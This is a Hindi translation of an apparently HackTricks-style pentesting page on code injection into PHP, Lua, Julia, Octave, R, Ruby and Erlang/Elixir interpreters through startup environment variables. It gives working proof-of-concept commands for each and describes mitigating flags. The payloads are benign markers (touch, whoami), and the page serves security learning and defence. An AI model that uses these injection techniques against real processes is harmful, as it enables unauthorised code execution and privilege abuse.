# <span class="translation-source-anchor" id="macos-interpreter-startup-injection-via-environment-variables"></span>पर्यावरण चरों के ज़रिए macOS इंटरप्रेटर स्टार्टअप इंजेक्शन

{{#include ../../../banners/hacktricks-training.md}}

ये रनटाइम-विशिष्ट तकनीकें विरासत में मिले पर्यावरण चरों का उपयोग करके इच्छित वर्कलोड से पहले स्टार्टअप कॉन्फ़िगरेशन चुनती हैं, कोड प्रीलोड करती हैं या VM फ़्लैग उपलब्ध कराती हैं। कुछ रूप फ़ाइल-आधारित होते हैं; Lua और Erlang इनलाइन कोड चलाने का भी समर्थन करते हैं।

## <span class="translation-source-anchor" id="php-startup-configuration"></span>PHP स्टार्टअप कॉन्फ़िगरेशन

### <span class="translation-source-anchor" id="phprc--php_ini_scan_dir-and-auto_prepend_file"></span>`PHPRC` / `PHP_INI_SCAN_DIR` और `auto_prepend_file`

PHP CLI और CGI हर बार चलाए जाने पर कॉन्फ़िगरेशन पढ़ते हैं। `PHPRC` से हमलावर द्वारा पढ़ी जा सकने वाली `php.ini` चुनी जा सकती है, जबकि `PHP_INI_SCAN_DIR` अतिरिक्त `.ini` फ़ाइलों को स्कैन करने वाली डायरेक्टरी बदल सकता है। `auto_prepend_file` निर्देश PHP से अनुरोधित स्क्रिप्ट से पहले एक फ़ाइल पार्स करवाता है, इसलिए इस संयोजन से स्टार्टअप पर कोड निष्पादन होता है।<sup>[[1]](#references)[[2]](#references)</sup>

```bash
cat >/tmp/php-payload.php <<'PHP'
<?php file_put_contents('/tmp/php-prepend-executed', 'ok'); ?>
PHP
echo 'auto_prepend_file=/tmp/php-payload.php' >/tmp/attacker-php.ini

PHPRC=/tmp/attacker-php.ini php victim.php
```

एक विकल्प ऐसी डायरेक्टरी है जिसमें `.ini` फ़ाइल हो:

```bash
mkdir -p /tmp/php-conf.d
echo 'auto_prepend_file=/tmp/php-payload.php' >/tmp/php-conf.d/99-prepend.ini
PHP_INI_SCAN_DIR=/tmp/php-conf.d php victim.php
```

`-n` विकल्प `php.ini` को अनदेखा करता है; स्पष्ट रूप से दिया गया विश्वसनीय `-c` पथ, `PHPRC` को प्राथमिकता देता है। ध्यान रखें कि लंबे समय तक चलने वाला सर्वर SAPI आम तौर पर वेब सर्वर शुरू होने पर कॉन्फ़िगरेशन पढ़ता है, जबकि CLI और CGI इसे हर बार चलाए जाने पर पढ़ते हैं।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lua-startup-code"></span>Lua स्टार्टअप कोड

### `LUA_INIT`

कमांड-लाइन विकल्पों या लक्ष्य स्क्रिप्ट को संसाधित करने से पहले, स्टैंडअलोन Lua इंटरप्रेटर `LUA_INIT_<major>_<minor>` चलाता है या, यदि संस्करण-विशिष्ट चर मौजूद न हो, तो `LUA_INIT` चलाता है। `@` से शुरू होने वाला मान किसी फ़ाइल का नाम बताता है; किसी अन्य मान का सीधे Lua कोड के रूप में मूल्यांकन किया जाता है। इससे फ़ाइल-आधारित और बिना फ़ाइल वाले, दोनों तरह के स्टार्टअप निष्पादन संभव होते हैं।<sup>[[3]](#references)</sup>

```bash
# File-backed
echo 'os.execute("touch /tmp/lua-init-executed")' >/tmp/lua-init.lua
LUA_INIT_5_4=@/tmp/lua-init.lua lua victim.lua

# Fileless
LUA_INIT='os.execute("touch /tmp/lua-inline-executed")' lua victim.lua
```

सटीक संस्करण-विशिष्ट नाम इंटरप्रेटर के अनुसार बदलता है, उदाहरण के लिए `LUA_INIT_5_4`। `lua -E` स्टार्टअप कोड और Lua मॉड्यूल पथों समेत सभी पर्यावरण चरों को अनदेखा करता है।

## <span class="translation-source-anchor" id="julia-startup-depot"></span>Julia स्टार्टअप डिपो

### <span class="translation-source-anchor" id="julia_depot_path-and-startupjl"></span>`JULIA_DEPOT_PATH` और `startup.jl`

Julia सामान्यतः स्टार्टअप पर अपने पहले डिपो से `config/startup.jl` चलाता है। `JULIA_DEPOT_PATH` डिपो की सूची नियंत्रित करता है, इसलिए इसे हमलावर द्वारा पढ़े जा सकने वाले ट्री पर सेट करने से अपने-आप लोड होने वाली स्टार्टअप फ़ाइल का पथ बदल जाता है।<sup>[[4]](#references)[[5]](#references)</sup>

```bash
mkdir -p /tmp/julia-depot/config
echo 'run(`touch /tmp/julia-startup-executed`)' >/tmp/julia-depot/config/startup.jl

# A trailing empty entry expands to Julia's default depots.
JULIA_DEPOT_PATH=/tmp/julia-depot: julia victim.jl
```

अंतिम सेपरेटर तब उपयोगी होता है जब पीड़ित को अपने सामान्य पैकेजों की भी ज़रूरत हो। `julia --startup-file=no` इस स्टार्टअप फ़ाइल को निष्क्रिय करता है। लॉन्च से पहले यह चर हटाएँ, क्योंकि यह पैकेज रजिस्ट्री, एनवायरनमेंट, कैश और कोड लोड करने के स्थानों को भी नियंत्रित करता है।

## <span class="translation-source-anchor" id="gnu-octave-startup-files"></span>GNU Octave स्टार्टअप फ़ाइलें

### `OCTAVE_SITE_INITFILE` / `OCTAVE_VERSION_INITFILE`

GNU Octave स्टार्टअप के दौरान मान्य Octave कमांड वाली कई फ़ाइलें चलाता है। `OCTAVE_SITE_INITFILE` साइट-व्यापी स्टार्टअप फ़ाइल को ओवरराइड करता है और `OCTAVE_VERSION_INITFILE` संस्करण-विशिष्ट फ़ाइल को ओवरराइड करता है, जिससे इनमें से कोई भी चर हमलावर द्वारा पढ़ी जा सकने वाली फ़ाइल पर स्वचालित निष्पादन को पुनर्निर्देशित कर सकता है।<sup>[[6]](#references)</sup>

```bash
cat >/tmp/octave-startup.m <<'OCTAVE'
system('touch /tmp/octave-startup-executed');
OCTAVE

OCTAVE_SITE_INITFILE=/tmp/octave-startup.m octave-cli --quiet victim.m
```

`--no-init-file` केवल उपयोगकर्ता फ़ाइलों, जैसे `~/.octaverc`, को छोड़ता है; यह ऊपर दिए गए साइट-फ़ाइल ओवरराइड को **नहीं** रोकता। साइट फ़ाइलों के लिए `--no-site-file` या सभी स्टार्टअप फ़ाइलों को निष्क्रिय करने के लिए `--norc` / `-f` का उपयोग करें।<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="r-startup-profiles-and-package-loading"></span>R स्टार्टअप प्रोफ़ाइलें और पैकेज लोडिंग

### `R_PROFILE_USER` / `R_PROFILE`

स्टार्टअप पर R, R कोड वाली साइट और उपयोगकर्ता प्रोफ़ाइल फ़ाइलें सोर्स करता है। `R_PROFILE` साइट प्रोफ़ाइल चुनता है और `R_PROFILE_USER` उपयोगकर्ता प्रोफ़ाइल चुनता है, जिससे विरासत में मिला पर्यावरण इनमें से किसी भी फ़ाइल खोज को हमलावर द्वारा पढ़ी जा सकने वाली फ़ाइल पर पुनर्निर्देशित कर सकता है।<sup>[[8]](#references)</sup>

```bash
echo 'file.create("/tmp/r-profile-executed")' >/tmp/attacker.Rprofile
R_PROFILE_USER=/tmp/attacker.Rprofile Rscript victim.R
```

`--no-init-file` उपयोगकर्ता प्रोफ़ाइल छोड़ता है, `--no-site-file` साइट प्रोफ़ाइल छोड़ता है, और `--vanilla` इन दोनों सुरक्षा उपायों को शामिल करता है। R पहले `R_ENVIRON` और `R_ENVIRON_USER` से चुनी गई पर्यावरण फ़ाइलों को संसाधित करता है, लेकिन वे फ़ाइलें केवल चर सेट करती हैं; प्रोफ़ाइल चर मनमाने कोड निष्पादन का प्रत्यक्ष साधन हैं।

### <span class="translation-source-anchor" id="r_default_packages--r_script_default_packages-and-library-paths"></span>`R_DEFAULT_PACKAGES` / `R_SCRIPT_DEFAULT_PACKAGES` और लाइब्रेरी पथ

R स्टार्टअप के दौरान `R_DEFAULT_PACKAGES` में कॉमा से अलग किए गए पैकेज अटैच करता है। `Rscript`, `R_SCRIPT_DEFAULT_PACKAGES` को प्राथमिकता देता है। इनमें से किसी भी वेरिएबल को `R_LIBS`, `R_LIBS_USER` या `R_LIBS_SITE` के साथ मिलाने पर R किसी हमलावर-नियंत्रित इंस्टॉल किए गए पैकेज को ढूँढ़कर लोड कर सकता है; उसका `.onLoad` या `.onAttach` हुक अपने-आप चलता है।<sup>[[8]](#references)[[9]](#references)</sup>

```bash
# Assume an installed package named htpayload exists below /tmp/r-library.
R_LIBS_USER=/tmp/r-library \
R_DEFAULT_PACKAGES=htpayload \
R --no-save --no-restore --silent

R_LIBS_USER=/tmp/r-library \
R_SCRIPT_DEFAULT_PACKAGES=htpayload \
Rscript victim.R
```

इसके लिए संरचनात्मक रूप से वैध इंस्टॉल किया गया R पैकेज चाहिए, केवल कोई अलग-थलग `.R` फ़ाइल नहीं। `--vanilla` सीधे इनहेरिट किए गए वेरिएबल साफ़ नहीं करता, इसलिए किसी भरोसेमंद रैपर को प्रोफ़ाइल फ़ाइलें बंद करने के साथ-साथ डिफ़ॉल्ट-पैकेज और लाइब्रेरी-पथ वेरिएबल भी अनसेट या बदलने चाहिए।

## <span class="translation-source-anchor" id="ruby-loader-options"></span>Ruby लोडर विकल्प

### RUBYOPT

स्क्रिप्ट चलाने से पहले Ruby, `RUBYOPT` एनवायरनमेंट वेरिएबल से समर्थित कमांड-लाइन स्विच पार्स करता है। Ruby, `RUBYOPT` में `-e` के ज़रिए कोड चलाने की अनुमति नहीं देता, लेकिन `-I` लाइब्रेरी-खोज डायरेक्टरी को सबसे आगे जोड़ सकता है और `-r` किसी लाइब्रेरी को आवश्यक कर सकता है। इसलिए, हमलावर-नियंत्रित एनवायरनमेंट वेरिएबल के साथ Ruby लॉन्च करने वाली प्रक्रिया से हमलावर-नियंत्रित Ruby कोड लोड कराया जा सकता है।<sup>[[10]](#references)</sup>

`/tmp/inject.rb` बनाएँ:

```ruby:inject.rb
puts `whoami`
```

`hello.rb` जैसी एक सामान्य Ruby स्क्रिप्ट बनाएँ:

```ruby:hello.rb
puts 'Hello, World!'
```

इसे नियंत्रित `RUBYOPT` मान के साथ चलाएँ:

```bash
RUBYOPT="-I/tmp -rinject" ruby hello.rb
```

इस व्यवहार को बंद करने के लिए, स्क्रिप्ट के नाम से **पहले** `--disable=rubyopt` (या `--disable-rubyopt`) दें:<sup>[[10]](#references)</sup>

```bash
RUBYOPT="-I/tmp -rinject" ruby --disable=rubyopt hello.rb
```

`hello.rb` के बाद लिखा गया विकल्प स्क्रिप्ट को `ARGV` में दिया जाता है; इससे `RUBYOPT` की Ruby द्वारा पहले की गई प्रोसेसिंग बंद नहीं होती।<sup>[[10]](#references)</sup>

```bash
# This still loads /tmp/inject.rb because --disable-rubyopt is an argument to hello.rb.
RUBYOPT="-I/tmp -rinject" ruby hello.rb --disable-rubyopt
```

### RUBYLIB

`RUBYOPT` में `-I` से लोड डायरेक्टरी को सबसे आगे जोड़ने के बजाय, अलग `RUBYLIB` एनवायरनमेंट वेरिएबल Ruby के `$LOAD_PATH` में डायरेक्टरी जोड़ता है। `RUBYOPT=-r<module>` के साथ मिलाने पर, `RUBYOPT` में `-I` की ज़रूरत के बिना हमलावर का कोड लोड हो जाता है:<sup>[[10]](#references)</sup>

```bash
echo "puts \`whoami\`" > /tmp/inject.rb
RUBYLIB=/tmp RUBYOPT=-rinject ruby hello.rb
```

## <span class="translation-source-anchor" id="erlang-and-elixir-vm-flags"></span>Erlang और Elixir VM फ़्लैग

### <span class="translation-source-anchor" id="erl_aflags-erl_flags-and-erl_zflags"></span>`ERL_AFLAGS`, `ERL_FLAGS` और `ERL_ZFLAGS`

`erl` लॉन्चर `ERL_AFLAGS` को अपनी कमांड लाइन की शुरुआत में और `ERL_FLAGS` / `ERL_ZFLAGS` को अंत में जोड़ता है। चूँकि `-eval` VM के शुरू होते समय Erlang एक्सप्रेशन का मूल्यांकन करता है, ये वेरिएबल इच्छित वर्कलोड से पहले, बिना फ़ाइल के कोड चलाने की सुविधा दे सकते हैं।<sup>[[11]](#references)</sup>

```bash
ERL_AFLAGS="-noshell -eval 'file:write_file(\"/tmp/erl-aflags-executed\", <<\"ok\">>).' -s init stop" erl
```

Elixir, Mix, Phoenix और कई Elixir रिलीज़ अंततः Erlang VM शुरू करते हैं और ये फ़्लैग इनहेरिट कर सकते हैं। सटीक रिलीज़ रैपर की पुष्टि करें: यह VM आर्ग्युमेंट फिर से बना सकता है या उन्हें सैनिटाइज़ कर सकता है, जबकि कुछ टूलिंग स्पष्ट रूप से `ERL_AFLAGS`, `ERL_ZFLAGS` या `ELIXIR_ERL_OPTIONS` का समर्थन करती है।<sup>[[12]](#references)</sup>

फ़ाइल-आधारित अधिकांश तरीकों से अलग, `-eval` पेलोड के लिए हमलावर-नियंत्रित फ़ाइल की ज़रूरत नहीं होती। रनटाइम शुरू करने से पहले किसी भरोसेमंद रैपर को Erlang के तीनों फ़्लैग वेरिएबल (और Elixir के लिए `ELIXIR_ERL_OPTIONS`) साफ़ करने चाहिए; अलग-अलग VM फ़्लैग को अनुमति-सूची में डालने की कोशिश न करें, जब तक पार्सर और उनका क्रम पूरी तरह समझ में न आ जाए।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [PHP कॉन्फ़िगरेशन फ़ाइल](https://www.php.net/manual/en/configuration.file.php)
- [2] [PHP `auto_prepend_file`](https://www.php.net/manual/en/ini.core.php#ini.auto-prepend-file)
- [3] [Lua 5.4 स्टैंडअलोन इंटरप्रेटर](https://www.lua.org/manual/5.4/manual.html#7)
- [4] [Julia कमांड-लाइन इंटरफ़ेस: स्टार्टअप फ़ाइल](https://docs.julialang.org/en/v1/manual/command-line-interface/#Startup-file)
- [5] [Julia पर्यावरण चर: `JULIA_DEPOT_PATH`](https://docs.julialang.org/en/v1/manual/environment-variables/#JULIA_DEPOT_PATH)
- [6] [GNU Octave स्टार्टअप फ़ाइलें](https://docs.octave.org/latest/Startup-Files.html)
- [7] [GNU Octave कमांड लाइन विकल्प](https://docs.octave.org/latest/Command-Line-Options.html)
- [8] [R सत्र की शुरुआत में आरंभीकरण](https://stat.ethz.ch/R-manual/R-devel/library/base/html/Startup.html)
- [9] [R स्थापना और प्रशासन: ऐड-ऑन पैकेज](https://stat.ethz.ch/CRAN/doc/manuals/r-release/R-admin.html)
- [10] [Ruby दस्तावेज़ीकरण - Ruby कमांड-लाइन विकल्प](https://ruby-doc.org/3.4/ruby/options_md.html)
- [11] [`erl` कमांड और पर्यावरण चर](https://www.erlang.org/doc/apps/erts/erl_cmd.html)
- [12] [Elixir रिलीज़ और VM पर्यावरण विकल्प](https://hexdocs.pm/elixir/releases.html#operating-system-scripts)

{{#include ../../../banners/hacktricks-training.md}}
